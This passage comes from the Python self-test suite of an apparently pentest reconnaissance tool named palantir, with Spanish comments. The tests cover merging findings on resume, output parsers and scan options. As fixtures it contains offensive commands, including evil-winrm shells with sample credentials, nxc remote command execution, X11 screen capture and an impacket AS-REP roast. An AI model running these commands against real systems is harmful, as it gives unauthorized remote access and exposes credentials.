    _rt = _norm_fp(dict(_ser_fp_out))
    assert _rt.get("_cmd_for") == {"x": ["cmd A"]} and "cmd_for" not in _rt, _rt
    # --resume completo (bug real tombwatcher): un footprint de credenciales con un Pwn3d! y su comando
    # vinculado, serializado y RECARGADO, debe seguir enseñando EL comando de SU credencial en
    # quick_wins — no injertar el de otra (que es lo que pasaba al perderse _cmd_for en el round-trip).
    _rsm_dir = Path(tempfile.mkdtemp())
    _rsm_fp = {"proto": "reuse-winrm", "title": "WINRM", "ports": [5985], "steps": [],
               "findings": [("critica", "WINRM: credencial aportada «john:1234» da acceso de ADMINISTRADOR (Pwn3d!)")],
               "next": ["evil-winrm -i 10.0.0.1 -u john -p 1234   # shell"], "phase": "creds_provided"}
    _attach_cmd(_rsm_fp, "WINRM: credencial aportada «john:1234» da acceso de ADMINISTRADOR (Pwn3d!)",
                ["evil-winrm -i 10.0.0.1 -u john -p 1234   # shell"])   # como la rama pwn ya arreglada (F3)
    with _ctx.redirect_stdout(_io.StringIO()), _ctx.redirect_stderr(_io.StringIO()):
        globals()["build_html"] = lambda *a, **k: None
        try:
            write_reports(_rsm_dir, "10.0.0.1", _wr_svc, {}, [_rsm_fp], [], [], {}, [], None, quiet=True, phases_done=[])
        finally:
            globals()["build_html"] = _real_bh
    _rsm_reloaded = _norm_fp(json.loads((_rsm_dir / "findings.json").read_text())["footprints"][0])
    # footprint anónimo con un evil-winrm de OTRA credencial en el pool (como en el run real)
    _rsm_anon = {"proto": "winrm", "title": "WinRM", "ports": [5985], "steps": [], "findings": [],
                 "next": ["evil-winrm -i 10.0.0.1 -u henry -p 'H3nry!'   # shell"], "missing": []}
    _rsm_qw = next(w for w in quick_wins([_rsm_anon, _rsm_reloaded]) if "Pwn3d" in w["title"])
    assert _rsm_qw["targeted"] is True, _rsm_qw
    assert all("-u john" in c for c in _rsm_qw["cmds"]) and not any("henry" in c for c in _rsm_qw["cmds"]), _rsm_qw
    # _merge_creds_provided_footprint combina los _cmd_for de OLD (recargado) y NEW (fresco)
    _mg = _merge_creds_provided_footprint(
        {"proto": "reuse-smb", "findings": [["critica", "A"]], "next": ["cmdA"], "_cmd_for": {"A": ["cmdA"]}},
        {"proto": "reuse-smb", "findings": [("critica", "B")], "next": ["cmdB"], "_cmd_for": {"B": ["cmdB"]}})
    assert _mg["_cmd_for"] == {"A": ["cmdA"], "B": ["cmdB"]}, _mg["_cmd_for"]   # ambos sobreviven

    # _phase_fail: una fase que peta se registra en error.log y NO re-lanza (el run sigue → hay informe final)
    _pf_dir = Path(tempfile.mkdtemp())
    try:
        raise RuntimeError("boom-fase")
    except Exception as _pe:
        with _ctx.redirect_stdout(_io.StringIO()), _ctx.redirect_stderr(_io.StringIO()):
            _phase_fail("test", _pe, _pf_dir)
    assert (_pf_dir / "error.log").is_file() and "boom-fase" in (_pf_dir / "error.log").read_text()
    # _norm_fp: rellena claves que faltan en footprints reutilizados (--resume de json viejo) sin pisar las que hay
    _nf = _norm_fp({"proto": "ftp"})
    assert _nf["findings"] == [] and _nf["next"] == [] and _nf["steps"] == [] and _nf["title"] == "FTP"
    assert _norm_fp({"proto": "smb", "findings": [["alta", "x"]], "title": "SMB"})["findings"] == [["alta", "x"]]

    # _merge_creds_provided_footprint: ACUMULA credenciales aportadas entre --resume en vez de
    # perder las de antes — bug real: un --resume nunca recargaba _phase=="creds_provided" del
    # findings.json viejo, así que probar una credencial NUEVA (o relanzar sin ninguna) borraba
    # en silencio TODO lo que una credencial anterior ya había confirmado (findings.json se
    # sobreescribe entero). 'old' simula venir de JSON (findings como LISTAS, no tuplas — así
    # era tras json.loads) para probar que el dedup no asume un tipo concreto.
    _mcp_old = {"proto": "reuse-smb", "title": "x", "ports": [445],
                "steps": [{"cmd": "nxc smb ip -u user1 -p ***", "output": "ok1", "ok": True}],
                "findings": [["alta", "SMB: credencial aportada válida — «user1:pass1»"]],
                "next": ["nxc smb ip -u user1 -p pass1 -x whoami"], "missing": []}
    _mcp_new = {"proto": "reuse-smb", "title": "x", "ports": [445],
                "steps": [{"cmd": "nxc smb ip -u user2 -p ***", "output": "ok2", "ok": True}],
                "findings": [("critica", "SMB: credencial aportada «user2:pass2» da acceso de ADMINISTRADOR (Pwn3d!)")],
                "next": ["nxc smb ip -u user2 -p pass2 -x whoami"], "missing": ["enum4linux-ng"]}
    _mcp = _merge_creds_provided_footprint(_mcp_old, _mcp_new)
    assert len(_mcp["findings"]) == 2
    assert any("user1:pass1" in t for _s, t in _mcp["findings"])    # lo de user1 NO se pierde…
    assert any("user2:pass2" in t for _s, t in _mcp["findings"])    # …y lo de user2 también está
    assert _mcp["findings"][0][1] == _mcp_new["findings"][0][1]     # lo más reciente (user2) va PRIMERO
    assert len(_mcp["steps"]) == 2 and _mcp["missing"] == ["enum4linux-ng"]
    assert len(_mcp["next"]) == 2
    # Exactamente la MISMA entrada repetida (misma credencial re-probada) no se duplica.
    _mcp_dup = _merge_creds_provided_footprint(_mcp_old, dict(_mcp_old))
    assert len(_mcp_dup["findings"]) == 1 and len(_mcp_dup["steps"]) == 1
    # Bug real (HTB Voleur, --resume justo tras actualizar palantir v2.30.0→v2.30.1): la MISMA
    # credencial («svc_winrm») reprobada este run, pero el texto del hallazgo NUEVO es distinto
    # del VIEJO (la redacción del rechazo STATUS_NOT_SUPPORTED cambió entre versiones) — antes
    # _norm_finding_key no lo pillaba (el texto entero difiere, no solo un "(cred X)") y el
    # hallazgo VIEJO sobrevivía JUNTO al nuevo, mostrando dos versiones contradictorias del MISMO
    # intento. _finding_cred_users debe reconocer que ambos hablan de «svc_winrm» y descartar
    # el de OLD aunque el texto no coincida en absoluto.
    _krbv_old = {"proto": "reuse-ldap", "title": "x", "ports": [389], "steps": [], "missing": [], "next": [],
                 "findings": [["media", "LDAP: nxc rechazó la credencial aportada «svc_winrm:AFire...» con "
                                        "STATUS_NOT_SUPPORTED — NO la des por inválida: suele indicar NTLM "
                                        "restringido/deshabilitado en el DC."]]}
    _krbv_new = {"proto": "reuse-ldap", "title": "x", "ports": [389], "steps": [], "missing": [], "next": [],
                 "findings": [("media", "LDAP: nxc rechazó la credencial aportada «svc_winrm:AFire...» con "
                                        "STATUS_NOT_SUPPORTED, y el reintento automático por Kerberos TAMBIÉN "
                                        "la rechazó — ya no es solo NTLM restringido.")]}
    _krbv = _merge_creds_provided_footprint(_krbv_old, _krbv_new)
    assert len(_krbv["findings"]) == 1, _krbv["findings"]              # el viejo NO sobrevive junto al nuevo
    assert "TAMBIÉN la rechazó" in _krbv["findings"][0][1], _krbv["findings"]   # se queda el nuevo (más reciente)
    # pero una credencial DISTINTA no retesteada este run (texto totalmente distinto, sin «user»
    # en común con NEW) sigue conservándose tal cual — el fix no debe volverse una purga general.
    _krbv_old2 = {"findings": [["info", "LDAP base DN: DC=voleur,DC=htb"]]}
    _krbv2 = _merge_creds_provided_footprint(_krbv_old2, _krbv_new)
    assert len(_krbv2["findings"]) == 2, _krbv2["findings"]

    # _norm_finding_key + dedup de nivel-dominio en la fusión: un hallazgo "(cred X)" (noPac,
    # Domain Admins, MAQ, sin bloqueo…) NO se duplica entre run viejo y nuevo solo porque dos
    # credenciales distintas lo confirmaron — es propiedad del dominio. Los per-credencial de
    # verdad («X:pass», Pwn3d!) SÍ se conservan por separado.
    assert _norm_finding_key(("critica", "SMB (cred BR086): ¡noPac! DC vulnerable")) \
        == _norm_finding_key(("critica", "SMB (cred mssqlsvc): ¡noPac! DC vulnerable"))
    assert _norm_finding_key(("alta", "LDAP: credencial aportada válida — «BR086:x»")) \
        != _norm_finding_key(("alta", "LDAP: credencial aportada válida — «mssqlsvc:y»"))   # per-cred: no colapsa
    _dom_old = {"proto": "reuse-smb", "title": "x", "ports": [445], "steps": [], "missing": [], "next": [],
                "findings": [["critica", "SMB (cred BR086): ¡noPac! DC vulnerable a CVE-2021-42278/42287"],
                             ["alta", "AD (cred BR086): 'Domain Admins' — 1 miembro(s): Administrator"],
                             ["alta", "SMB: credencial aportada válida — «BR086:Welcome1»"]]}
    _dom_new = {"proto": "reuse-smb", "title": "x", "ports": [445], "steps": [], "missing": [], "next": [],
                "findings": [("critica", "SMB (cred mssqlsvc): ¡noPac! DC vulnerable a CVE-2021-42278/42287"),
                             ("alta", "AD (cred mssqlsvc): 'Domain Admins' — 1 miembro(s): Administrator"),
                             ("alta", "SMB: credencial aportada válida — «mssqlsvc:***»")]}
    _dom = _merge_creds_provided_footprint(_dom_old, _dom_new)
    _dom_txt = [t for _s, t in _dom["findings"]]
    assert sum("noPac" in t for t in _dom_txt) == 1, _dom_txt          # noPac: UNA vez (nivel dominio)
    assert sum("'Domain Admins'" in t for t in _dom_txt) == 1, _dom_txt  # Domain Admins: UNA vez
    assert any("BR086:Welcome1" in t for t in _dom_txt)               # las credenciales válidas de AMBOS se conservan
    assert any("mssqlsvc" in t for t in _dom_txt)

    # Regresión CRÍTICA: el informe "temprano" de run_one (antes de la Fase 5, con banner +
    # auto-refresh) NO debe vaciar findings.json en un --resume con datos previos buenos. El bug:
    # antes se llamaba a write_reports(..., [], [], ..., phases_done=[], ...) a secas, PISANDO
    # el findings.json de un run anterior con uno vacío antes de que la Fase 5 real lo recalculara
    # — si el proceso se interrumpía (Ctrl-C) o petaba antes del write_reports FINAL, ese
    # findings.json quedaba vacío PARA SIEMPRE. El fix: reutilizar lo que ya haya en `prev` en vez
    # de vaciarlo. Se simula aquí EXACTAMENTE lo que run_one calcula ahora (_early_footprints/
    # _early_phases_done) y se confirma, con write_reports de verdad (no un mock), que el
    # findings.json resultante conserva los datos del `prev` en vez de quedar a [].
    _prevgood = {"footprints": [{"proto": "smb", "title": "SMB", "findings": [["alta", "share legible"]], "ports": [445]}],
                 "phases_done": ["footprint", "searchsploit", "creds_default"], "vulns": []}
    _early_dir = Path(tempfile.mkdtemp())
    _early_footprints_sim = [_norm_fp(f) for f in _prevgood.get("footprints", [])] if _prevgood else []
    _early_phases_sim = list(_prevgood.get("phases_done", [])) if _prevgood else []
    with _ctx.redirect_stdout(_io.StringIO()):
        write_reports(_early_dir, "1.2.3.4", _wr_svc, {}, _early_footprints_sim, [], [], {}, [], None,
                      preliminary=True, quiet=True, phases_done=_early_phases_sim)
    _early_json = json.loads((_early_dir / "findings.json").read_text())
    assert _early_json["footprints"] and _early_json["footprints"][0]["proto"] == "smb", _early_json
    assert _early_json["phases_done"] == ["footprint", "searchsploit", "creds_default"], _early_json
    # sin `prev` (primer run, no --resume, o --resume sin findings.json previo): sigue arrancando
    # en blanco como siempre — el fix no inventa datos que no existían.
    _prevnone = None
    assert ([_norm_fp(f) for f in _prevnone.get("footprints", [])] if _prevnone else []) == []
    assert (list(_prevnone.get("phases_done", [])) if _prevnone else []) == []

    # Regresión: phases_done solo marca una fase como "hecha" si de verdad se completó (reutilizada
    # de un prev_phases válido, o terminó sin que _phase_fail la atrapara) — antes se construía
    # mirando SOLO los flags de CLI, así que una fase que petaba y caía en _phase_fail se guardaba
    # igual como "hecha" en findings.json, y un futuro --resume se la saltaba dándola por buena.
    footprint_ok = searchsploit_ok = creds_default_ok = False   # simula el caso "la fase petó"
    _phases_done_sim = []
    if footprint_ok:
        _phases_done_sim.append("footprint")
    if searchsploit_ok:
        _phases_done_sim.append("searchsploit")
    if creds_default_ok:
        _phases_done_sim.append("creds_default")
    assert _phases_done_sim == []   # ninguna se completó → ninguna debe marcarse "hecha"
    footprint_ok = True   # simula el caso "se completó bien" (o se reutilizó de prev_phases)
    _phases_done_sim2 = ["footprint"] if footprint_ok else []
    assert _phases_done_sim2 == ["footprint"]
    (_lpf_dir / "findings.json").write_text(json.dumps({"ports": _svcs_a}), encoding="utf-8")
    assert _load_prev_findings(_lpf_dir)["ports"] == _svcs_a

    # Regresión REAL (operador real, --resume tras aportar -u/-p): un SMBGhost crítico del
    # escaneo ORIGINAL (footprint de Fase 5, SIN credenciales) desaparecía ENTERO del informe
    # en el --resume siguiente — junto con TODO lo demás de esa fase (ADWS, Kerberos anónimo,
    # LDAP signing…). Causa real: write_reports() escribía la metadata de fase bajo '_phase'
    # (con guion bajo), y el propio filtro "no serializar claves que empiecen por '_'" de
    # write_reports (unas líneas más arriba) la borraba ANTES de guardar — así que
    # 'f.get("phase") == "footprint"' en run_one() NUNCA casaba con nada recién cargado de
    # disco, y el footprint se vaciaba en silencio en CADA --resume, no como caso raro. Esto
    # reproduce el ciclo completo real: write_reports() escribe → _load_prev_findings() relee →
    # el MISMO filtro que usa run_one() para decidir qué reutilizar.
    _ghost_fp_sim = {"proto": "smb", "title": "SMB", "ports": [445], "steps": [],
                     "findings": [("critica", "SMB: SMBGhost (CVE-2020-0796, CVSS 10.0 — el máximo posible) — "
                                             "POTENCIALMENTE VULNERABLE")],
                     "next": [], "missing": [], "phase": "footprint"}
    _resume_svcs = [{"port": 445, "proto": "tcp", "name": "microsoft-ds", "product": "", "version": "",
                      "extrainfo": "", "banner": "", "scripts": {}}]
    _resume_dir = Path(tempfile.mkdtemp())
    write_reports(_resume_dir, "10.0.0.1", _resume_svcs, {}, [_ghost_fp_sim], [], [], {}, [], None,
                  phases_done=["footprint"])
    _reloaded = _load_prev_findings(_resume_dir)
    assert _reloaded is not None
    _reused_footprint = [_norm_fp(f) for f in _reloaded.get("footprints", []) if f.get("phase") == "footprint"]
    assert len(_reused_footprint) == 1, _reloaded.get("footprints")
    assert any(s == "critica" and "SMBGhost" in t for s, t in _reused_footprint[0]["findings"]), _reused_footprint

    # ── Protocolos nuevos (finger / IPP-CUPS / X11 / git daemon): classify + parsers puros ──
    assert classify({"name": "finger", "port": 79}) == "finger"
    assert classify({"name": "", "port": 79}) == "finger"
    assert classify({"name": "ipp", "port": 631}) == "ipp"
    assert classify({"name": "cups", "port": 8631}) == "ipp"
    assert classify({"name": "x11", "port": 6000}) == "x11"
    assert classify({"name": "", "port": 6005}) == "x11"
    assert classify({"name": "", "port": 5906}) == "vnc"        # VNC (5900-5906) no se solapa con X11 (6000+)
    assert classify({"name": "git", "port": 9418}) == "gitdaemon"

    # finger: extracción de usuarios de una tabla real (cabecera y avisos fuera, sin duplicados)
    _finger_out = ("Login     Name       Tty      Idle  Login Time\n"
                   "root      root       *:0        1d  Mon 10:00\n"
                   "mrb3n     Ben         pts/0      -   Tue 09:00\n"
                   "root      root       console    2d  Sun 08:00\n"
                   "no such user\n")
    assert _parse_finger_users(_finger_out) == ["root", "mrb3n"]
    assert _parse_finger_users("") == []
    # #45: salida VERBOSE de GNU finger ('finger root@ip' → 'Login: root   Name: ...'): el 1er token
    # es 'Login:' (con ':') y antes se descartaba, perdiendo la cuenta confirmada.
    assert _parse_finger_users("Login: root   Name: root   Directory: /root   Shell: /bin/bash") == ["root"]
    # #12: merge_scripts funde el NSE en el puerto existente y ANEXA un puerto solo visto en el 2º
    # escaneo (antes se escribia en un dict desechable y se perdia).
    _ms_base = {"ports": [{"port": 445, "scripts": {"a": "1"}}], "host": {}}
    merge_scripts(_ms_base, {"ports": [{"port": 445, "scripts": {"b": "2"}},
                                       {"port": 139, "scripts": {"smb-vuln-ms17-010": "VULNERABLE"}}], "host": {"x": "y"}})
    assert _ms_base["ports"][0]["scripts"] == {"a": "1", "b": "2"}, _ms_base["ports"][0]["scripts"]
    assert any(p["port"] == 139 and p["scripts"].get("smb-vuln-ms17-010") == "VULNERABLE" for p in _ms_base["ports"]), _ms_base["ports"]
    assert _ms_base["host"] == {"x": "y"}

    # X11: ¿display abierto? · CUPS: versión de la cabecera Server/cuerpo
    assert _x11_access_granted("| x11-access: X server access is granted") is True
    assert _x11_access_granted("| x11-access: X server access is denied") is False
    assert _cups_version("Server: CUPS/2.4.2 IPP/2.1") == "2.4.2"
    assert _cups_version("Server: nginx") is None

    # _nxc_has_data: distingue una enum con DATOS de una sesión aceptada ([+]) pero sin
    # autorización (solo banner [*] + login [+] + error [-]). Es la compuerta que evita
    # lanzar --users/--groups/--pass-pol/etc. tras un login que no devuelve nada.
    _nxc_denied = ("SMB  10.10.10.11  445  DC01  [*] Windows Server 2019 Build 17763 x64\n"
                   "SMB  10.10.10.11  445  DC01  [+] nexura.htb\\: \n"
                   "SMB  10.10.10.11  445  DC01  [-] Error enumerating domain users: STATUS_ACCESS_DENIED\n")
    _nxc_rid_ok = ("SMB  10.10.10.11  445  DC01  [+] nexura.htb\\: \n"
                   "SMB  10.10.10.11  445  DC01  500: NEXURA\\Administrator (SidTypeUser)\n")
    _nxc_ldap_ok = ("LDAP  10.10.10.11  389  DC01  [+] nexura.htb\\: \n"
                    "LDAP  10.10.10.11  389  DC01  Administrator\n")
    assert _nxc_has_data(_nxc_denied) is False
    assert _nxc_has_data(_nxc_rid_ok) is True
    assert _nxc_has_data(_nxc_ldap_ok) is True
    assert _nxc_has_data("") is False
    assert _nxc_has_data("SMB  1.1.1.1  445  H  [+] dom\\: ") is False   # solo login, sin datos

    # L6: deep_scan con --stealth + connect scan (-sT) siendo root NO añade -f (nmap aborta con
    #     "Fragscan only works with…"); con -sS sí.
    _real_nr6, _real_pxml6, _real_root6, _real_conn6 = _nmap_run, parse_nmap_xml, is_root, CONNECT
    _cmds6 = []
    globals()["_nmap_run"] = lambda cmd, timeout, outfile: _cmds6.append(list(cmd))
    globals()["parse_nmap_xml"] = lambda f: None
    globals()["is_root"] = lambda: True
    try:
        for _conn6, _want_f in ((True, False), (False, True)):
            globals()["CONNECT"] = _conn6
            deep_scan("10.0.0.1", [80], Path(tempfile.gettempdir()), ["default"], "l6", "30s", stealth=True)
            assert ("-f" in _cmds6[-1]) == _want_f, (_conn6, _cmds6[-1])
    finally:
        globals()["_nmap_run"], globals()["parse_nmap_xml"] = _real_nr6, _real_pxml6
        globals()["is_root"], globals()["CONNECT"] = _real_root6, _real_conn6
    # L9: un hilo auxiliar (pool de ffuf) hereda commands.log y la etiqueta del hilo que lo crea con
    #     _tls_inherit; sin él, _log no escribía nada desde ese hilo.
    import concurrent.futures as _cf9
    _old_cl9, _old_tag9 = _commands_log(), getattr(_TLS, "tag", "")
    _cl9 = Path(tempfile.mkdtemp()) / "commands.log"
    _set_commands_log(_cl9)
    _TLS.tag = "[T] "
    try:
        _seen9 = []
        with _cf9.ThreadPoolExecutor(max_workers=1) as _ex9:
            _ex9.submit(lambda: _log("sin-herencia")).result()
            _ex9.submit(_tls_inherit(lambda: (_log("con-herencia"), _seen9.append(_TLS.tag)))).result()
        _txt9 = _cl9.read_text() if _cl9.exists() else ""
        assert "con-herencia" in _txt9 and "sin-herencia" not in _txt9, _txt9
        assert _seen9 == ["[T] "], _seen9
    finally:
        _set_commands_log(_old_cl9)
        _TLS.tag = _old_tag9
    # L2: el informe temprano solo arrastra footprints/phases_done del run anterior si es reutilizable.
    _prev2 = {"phases_done": ["footprint"], "footprints": [{"proto": "x"}]}
    assert _early_prev_state(_prev2, True) is _prev2
    assert _early_prev_state(_prev2, False) is None and _early_prev_state(None, True) is None
    # L3: un --resume con flags más estrechos conserva las fases ya hechas (no las pierde).
    assert _reuse_prev_phase({"footprint"}, "footprint", True)             # --no-footprint: se conserva
    assert _reuse_prev_phase({"footprint"}, "footprint", False)            # caso normal
    assert not _reuse_prev_phase({"footprint"}, "footprint", False, True)  # nikto/nuclei: repite
    assert _reuse_prev_phase({"footprint"}, "footprint", True, True)       # …salvo que la fase esté off
    assert not _reuse_prev_phase(set(), "creds_default", True)             # nada previo: nada que reutilizar
    # E1 (UDP): el ledger se alimenta de si el barrido UDP se hizo de verdad (sin root → aviso).
    _l1 = _coverage_ledger([], True, True, True, True, True, True, False)
    assert _l1 and any("barrido UDP" in t for _s, t in _l1["findings"]), _l1
    assert _coverage_ledger([], True, True, True, True, True, True, True) is None
    # L16: el prompt del cruce -U/-P acepta 'si'/'y' como los demás prompts s/N; vacío/EOF = no.
    assert _yes_answer("s") and _yes_answer("Si") and _yes_answer("y") and not _yes_answer("") and not _yes_answer("n")
    # A11: --min-rate / --source-port fuera de rango se rechazan con un error claro.
    _ns = argparse.Namespace
    assert _numeric_args_error(_ns(min_rate=5000, source_port=None)) is None
    assert _numeric_args_error(_ns(min_rate=5000, source_port=53)) is None
    assert "--min-rate" in _numeric_args_error(_ns(min_rate=0, source_port=None))
    assert "--min-rate" in _numeric_args_error(_ns(min_rate=-5, source_port=None))
    assert "--source-port" in _numeric_args_error(_ns(min_rate=5000, source_port=70000))
    assert "--source-port" in _numeric_args_error(_ns(min_rate=5000, source_port=0))
    # _fast_scan_timing: el modo túnel/pivot QUITA --min-rate (la causa de que se pierdan
    # puertos por un relay userland) y sube los reintentos; stealth tiene prioridad.
    assert _fast_scan_timing(False, False, 5000) == ["-T4", "--min-rate", "5000", "--max-retries", "2"]
    _tun = _fast_scan_timing(False, True, 5000)
    assert "--min-rate" not in _tun and _tun == ["-T3", "--max-retries", "10"], _tun
    assert _fast_scan_timing(True, True, 5000)[0] == "-T2"   # stealth gana sobre tunnel
    assert "--min-rate" not in _fast_scan_timing(True, False, 5000)

    # _fmt_elapsed: unidades a cero omitidas por la izquierda
    assert _fmt_elapsed(5) == "5s"
    assert _fmt_elapsed(75) == "1m 15s"
    assert _fmt_elapsed(3725) == "1h 2m 5s"

    # print_run_summary: no revienta y trae lo esencial (tiempo, puertos, severidad, 'empieza por')
    import contextlib as _ctx_sum
    import io as _io_sum
    _svc6000 = fake(port=6000, name="x11"); _svc6000["proto"] = "tcp"; _svc6000["state"] = "open"
    _fpx = _fp("x11", "X11", [6000])
    _fpx["findings"].append(("alta", "X11 en :6000 SIN control de acceso (display :0)"))
    _fpx["next"].append("xwd -display IP:0 -root -out /tmp/x11.xwd   # captura de pantalla")
    _sumbuf = _io_sum.StringIO()
    with _ctx_sum.redirect_stdout(_sumbuf):
        print_run_summary("10.10.10.9", "box.htb", Path(tempfile.mkdtemp()),
                          [_svc6000], {}, [_fpx], None, 754)
    # Sin ANSI: `palantir --selftest` en una terminal real colorea el resumen (C_* llevan códigos de
    # color cuando stdout es TTY) y «1 puerto» dejaba de ser subcadena contigua ('1\x1b[0m puerto(s)').
    _sumtxt = _ANSI_RE.sub("", _sumbuf.getvalue())
    assert "RESUMEN · 10.10.10.9 (box.htb)" in _sumtxt, _sumtxt
    assert "12m 34s" in _sumtxt and "1 puerto" in _sumtxt, _sumtxt
    assert "1 altas" in _sumtxt and "Empieza por" in _sumtxt, _sumtxt

    # render_footprint: footprints ligados al dominio (ports=[], p. ej. fp_whois/fp_ctlogs/
    # fp_dns_nameservers) no deben dejar un '()' colgando en pantalla — mismo criterio que
    # build_markdown ya aplicaba (ver "## WHOIS ()" arriba), pero el terminal no lo tenía.
    _rf_buf = _io_sum.StringIO()
    with _ctx_sum.redirect_stdout(_rf_buf):
        render_footprint([
            {"proto": "whois", "title": "WHOIS", "ports": [], "steps": [],
             "findings": [], "next": [], "missing": []},
            {"proto": "smb", "title": "SMB", "ports": [445], "steps": [],
             "findings": [], "next": [], "missing": []},
        ])
    _rftxt = _ANSI_RE.sub("", _rf_buf.getvalue())
    assert "▸ WHOIS ()" not in _rftxt and "▸ WHOIS \n" not in _rftxt, _rftxt   # sin '()' colgando
    assert "▸ WHOIS\n" in _rftxt and "▸ SMB (445)" in _rftxt, _rftxt          # con puertos, sí los lleva

    # _parse_kerbrute_users: saca el usuario de 'VALID USERNAME: user@dominio' (sin el
    # dominio), marca los '(no pre-auth)' como AS-REP roastables, tolera ANSI y dedup.
    _kb_out = ("2026/10/27 12:00:00 >  [+] VALID USERNAME:\t administrator@garfield.htb\n"
               "2026/10/27 12:00:01 >  [+] VALID USERNAME:\t jon@garfield.htb\n"
               "\x1b[32m2026/10/27 12:00:02 >  [+] jon has no pre auth required. VALID USERNAME:\t jon@garfield.htb\x1b[0m\n"
               "2026/10/27 12:00:03 >  Done! Tested 17 usernames\n")
    _kbu, _kbna = _parse_kerbrute_users(_kb_out)
    assert _kbu == ["administrator", "jon"], _kbu          # dedup + sin @dominio
    assert _kbna == ["jon"], _kbna                         # el '(no pre auth)' marcado aparte
    assert _parse_kerbrute_users("") == ([], [])
    assert _parse_kerbrute_users("nada que ver aquí") == ([], [])

    # _userenum_wordlist: en automático prefiere jsmith.txt (nombres de empleado realistas,
    # insidetrust/statistically-likely-usernames) a la shortlist genérica de seclists — pero
    # SOLO si el operador la instaló; si no, cae a la shortlist; sin ninguna, None (sugerencia
    # manual). Se parchea Path.is_file (no se toca el disco real) para controlar cuál "existe".
    _real_is_file = Path.is_file
    try:
        Path.is_file = lambda self: str(self) in (_JSMITH_USERLISTS[0], _SMALL_USERLISTS[0])
        assert _userenum_wordlist() == _JSMITH_USERLISTS[0]    # las dos "instaladas": gana jsmith
        Path.is_file = lambda self: str(self) == _SMALL_USERLISTS[0]
        assert _userenum_wordlist() == _SMALL_USERLISTS[0]      # solo la shortlist: cae a ella
        Path.is_file = lambda self: False
        assert _userenum_wordlist() is None                      # ninguna instalada: sugerencia manual
        assert _userenum_wordlist("/tmp/no-existe-de-verdad.txt") is None   # --userenum-wordlist a un fichero inexistente
        # Regresión #M7: una ruta inexistente en --userenum-wordlist se ignoraba en SILENCIO
        # (cae al modo automático sin avisar) — el operador creía que corría su lista grande.
        assert _userenum_wordlist_missing_warning("/tmp/no-existe-de-verdad.txt") is not None
        assert "/tmp/no-existe-de-verdad.txt" in _userenum_wordlist_missing_warning("/tmp/no-existe-de-verdad.txt")
        Path.is_file = lambda self: True
        assert _userenum_wordlist("/tmp/propia.txt") == "/tmp/propia.txt"   # --userenum-wordlist gana a todo lo automático
        assert _userenum_wordlist_missing_warning("/tmp/propia.txt") is None   # ruta existente: sin aviso
        assert _userenum_wordlist_missing_warning(None) is None                # no se pasó --userenum-wordlist
    finally:
        Path.is_file = _real_is_file
    # _kerbrute_timeout: el cap depende de CUÁL lista se use, no solo de si hay
    # --userenum-wordlist — jsmith.txt automática (~48 000 líneas) necesita más margen que la
    # shortlist (~17 nombres) aunque las dos sean "automáticas".
    assert _kerbrute_timeout(_SMALL_USERLISTS[0]) == 600
    assert _kerbrute_timeout(_JSMITH_USERLISTS[0]) == 1800
    _real_uwl = globals()["USERENUM_WORDLIST"]
    globals()["USERENUM_WORDLIST"] = "/tmp/xato-10M.txt"
    try:
        assert _kerbrute_timeout(_JSMITH_USERLISTS[0]) == 7200   # operador trajo la suya: gana el cap grande
    finally:
        globals()["USERENUM_WORDLIST"] = _real_uwl

    # fp_kerberos: con dominio + kerbrute + wordlist, ejecuta el userenum DE VERDAD, saca los
    # usuarios como hallazgo y los vuelca a <base>/ad_users.txt (fake de kerbrute/run_capture,
    # sin red). _userenum_wordlist se parchea para no depender de que seclists esté instalado.
    _kb_dir = Path(tempfile.mkdtemp())
    _real_kbbin = globals()["_kerbrute_bin"]; _real_wl = globals()["_userenum_wordlist"]
    _real_bwsf3 = globals()["_bin_with_sudo_fallback"]
    _real_have_kb3 = have
    _kb_cmds = []

    def _fake_kb_rc(cmd, timeout=None, quiet=False, **kw):
        _kb_cmds.append(cmd)
        return 0, _kb_out
    globals()["_kerbrute_bin"] = lambda: "FAKE_KERBRUTE"
    globals()["_userenum_wordlist"] = lambda arg=None: "/tmp/fake-users.txt"
    globals()["run_capture"] = _fake_kb_rc
    # have()=False fuerza el fallback manual de _try_clock_sync (determinista con/sin ntpdate
    # instalado en la máquina que corre el test) y evita que _fake_kb_rc confunda un intento
    # real de 'sudo -n ntpdate' con la salida mockeada de kerbrute.
    globals()["have"] = lambda name: False
    # impacket-scripts "instalado" (mockeado): el next-step de AS-REP roast con usuarios YA
    # encontrados (_kerbrute_userenum) debe usar el nombre RESUELTO, no "GetNPUsers.py" fijo —
    # mismo bug real confirmado por un operador en Kali que _impacket_suggest_bin de más arriba.
    globals()["_bin_with_sudo_fallback"] = lambda names, **kw: f"impacket-{names[0]}" if not names[0].startswith("impacket-") else names[0]
    try:
        _kbres = fp_kerberos("10.0.0.1", [{"port": 88, "name": "kerberos-sec", "scripts": {}}],
                             [{"port": 88, "name": "kerberos-sec", "scripts": {}}], {}, False,
                             domain="garfield.htb", base=_kb_dir)
    finally:
        globals()["_kerbrute_bin"], globals()["_userenum_wordlist"], globals()["run_capture"] = (
            _real_kbbin, _real_wl, _real_run_capture)
        globals()["_bin_with_sudo_fallback"] = _real_bwsf3
    assert any("userenum" in " ".join(c) for c in _kb_cmds), _kb_cmds
    _kbf = {(s, t) for s, t in _kbres["findings"]}
    assert any(s == "media" and "2 usuario" in t for s, t in _kbf), _kbf   # F1: enum de usuarios = media (no quick-win)
    assert any(s == "alta" and "SIN pre-auth" in t for s, t in _kbf), _kbf   # pero las cuentas sin pre-auth (hash crackeable) SÍ siguen siendo alta
    # F1: el hallazgo de usuarios enumerados NO lleva comando vinculado (_attach_cmd/_cmd_for) — el
    # AS-REP roast que antes salía como quick-win «-dirigido» ya no se le ata (palantir ya roastea).
    _kbu_txt = next(t for s, t in _kbf if "usuario(s) AD válidos por kerbrute" in t)
    assert _kbu_txt not in _kbres.get("_cmd_for", {}), _kbres.get("_cmd_for")
    assert not any(w["title"] == _kbu_txt for w in quick_wins([_kbres])), "enum de usuarios NO debe ser quick-win"
    # el GetNPUsers -no-pass sigue DISPONIBLE como paso manual en next[], solo que no es quick-win
    assert any("impacket-GetNPUsers" in n and "-no-pass" in n for n in _kbres["next"]), _kbres["next"]
    assert (_kb_dir / "ad_users.txt").read_text().split() == ["administrator", "jon"]

    # Regresión: ad_users.txt se MEZCLA, no se pisa — bug real reportado por un operador
    # ("me da 256 usuarios válidos si solo han sido 56 [por kerbrute]"): kerbrute escribe su
    # lista (56), luego una credencial válida dispara --users/--rid-brute (Fase 5d) que
    # encuentra el dominio COMPLETO y el write_text de ENTONCES borraba la de kerbrute
    # entera. _merge_write_ad_users debe conservar "administrator"/"jon" (ya en el fichero,
